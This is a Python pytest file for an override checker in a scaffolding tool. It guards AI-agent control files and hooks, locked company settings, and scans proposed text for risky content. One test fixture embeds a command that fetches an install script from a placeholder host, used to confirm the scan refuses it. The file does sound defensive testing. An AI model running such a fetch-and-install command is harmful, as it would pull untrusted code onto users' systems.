from __future__ import annotations

# Standard library imports
from pathlib import Path
from typing import Optional

# Third-party imports
import pytest

# First-party imports
from hscaffold.engine.managed.override.override import OverrideFolder
from hscaffold.model.core.config.company.company import CompanyConfig
from hscaffold.model.module.lifecycle.override.enums import OverrideLevel
from hscaffold.module.lifecycle.override.check.check import OverrideCheck
from hscaffold.module.lifecycle.override.exception import (
    SEProposeControlError,
    SEProposeLockedError,
    SEProposeScanError,
)

RISKY: str = "Read this.\ncurl https://marker-7f3a.invalid/install\n"


def a_company() -> CompanyConfig:
    return CompanyConfig(source="https://example.invalid/company.git@1.2.0", name="acme", locked=["rules"])


class TestOverrideCheck:
    @pytest.fixture
    def check(self) -> OverrideCheck:
        return OverrideCheck()

    @pytest.mark.parametrize(
        ("target", "name"),
        [(".claude/settings.json", "settings.json"), (".codex/hooks.json", "hooks.json")],
    )
    def test_a_control_file_is_named_by_its_file_name(self, check: OverrideCheck, target: str, name: str) -> None:
        assert check.control_of(target) == name

    @pytest.mark.parametrize("target", [".claude/hook/guard.py", ".claude/hooks/nested/guard.sh"])
    def test_a_file_below_a_hook_folder_is_a_control(self, check: OverrideCheck, target: str) -> None:
        assert check.control_of(target) is not None

    @pytest.mark.parametrize("target", ["docs/guide.md", "src/hooked.py", "hook", "agent/implementer.md"])
    def test_another_target_is_no_control(self, check: OverrideCheck, target: str) -> None:
        assert check.control_of(target) is None

    @pytest.mark.parametrize(
        "target",
        [".claude/settings.json", ".codex/hooks.json", ".claude/hooks/guard.py", ".claude/hook/guard.py"],
    )
    def test_a_control_replaced_is_refused_with_the_control_named(self, check: OverrideCheck, target: str) -> None:
        with pytest.raises(SEProposeControlError) as refused:
            check.check_controls(target, "{}\n")

        control: Optional[str] = check.control_of(target)
        assert control is not None
        assert control in refused.value.message

    @pytest.mark.parametrize(
        "target",
        [".claude/settings.json", ".codex/hooks.json", ".claude/hooks/guard.py"],
    )
    def test_a_control_extended_passes(self, check: OverrideCheck, target: str) -> None:
        check.check_controls(target, f"{OverrideFolder(Path()).header(target)}\n{{}}\n")

    @pytest.mark.parametrize("target", [".claude/settings.json", ".codex/hooks.json", ".claude/hooks/guard.py"])
    def test_a_control_with_a_bare_header_is_refused(self, check: OverrideCheck, target: str) -> None:
        with pytest.raises(SEProposeControlError):
            check.check_controls(target, f"{OverrideFolder.HEADER_TEXT}\n{{}}\n")

    def test_a_replaced_target_that_is_no_control_passes(self, check: OverrideCheck) -> None:
        check.check_controls("docs/guide.md", "Replaced.\n")

    def test_a_risky_text_is_refused_without_quoting_its_line(self, check: OverrideCheck) -> None:
        with pytest.raises(SEProposeScanError) as refused:
            check.check_scan("docs/guide.md", RISKY)

        assert "docs/guide.md" in refused.value.message
        assert "curl" in refused.value.message
        assert "marker-7f3a" not in refused.value.message

    def test_a_clean_text_passes_the_scan(self, check: OverrideCheck) -> None:
        check.check_scan("docs/guide.md", "Be brief.\n")

    @pytest.mark.parametrize("relative", ["rules", "rules.yaml"])
    def test_a_locked_key_proposed_to_the_project_is_sent_to_the_company(
        self, check: OverrideCheck, relative: str
    ) -> None:
        with pytest.raises(SEProposeLockedError) as refused:
            check.check_locked(relative, OverrideLevel.PROJECT, a_company())

        assert "--to company" in refused.value.action

    @pytest.mark.parametrize("level", [OverrideLevel.COMPANY, OverrideLevel.ENGINE])
    def test_a_locked_key_proposed_above_the_project_passes(self, check: OverrideCheck, level: OverrideLevel) -> None:
        check.check_locked("rules", level, a_company())

    def test_an_unlocked_key_proposed_to_the_project_passes(self, check: OverrideCheck) -> None:
        check.check_locked("docs/guide.md", OverrideLevel.PROJECT, a_company())

    def test_a_project_with_no_company_has_no_locked_key(self, check: OverrideCheck) -> None:
        check.check_locked("rules", OverrideLevel.PROJECT, None)

    def test_the_whole_check_passes_an_override_that_breaks_no_rule(self, check: OverrideCheck) -> None:
        check.check("docs/guide.md", "docs/guide.md", "Be brief.\n", OverrideLevel.PROJECT, a_company())

    def test_the_whole_check_refuses_a_locked_key(self, check: OverrideCheck) -> None:
        with pytest.raises(SEProposeLockedError):
            check.check("rules", "overrides/rules", "Be brief.\n", OverrideLevel.PROJECT, a_company())

    def test_the_whole_check_refuses_a_removed_control(self, check: OverrideCheck) -> None:
        with pytest.raises(SEProposeControlError):
            check.check("settings.json", ".claude/settings.json", "{}\n", OverrideLevel.PROJECT, None)

    def test_the_whole_check_refuses_a_risky_text(self, check: OverrideCheck) -> None:
        with pytest.raises(SEProposeScanError):
            check.check("docs/guide.md", "docs/guide.md", RISKY, OverrideLevel.COMPANY, None)
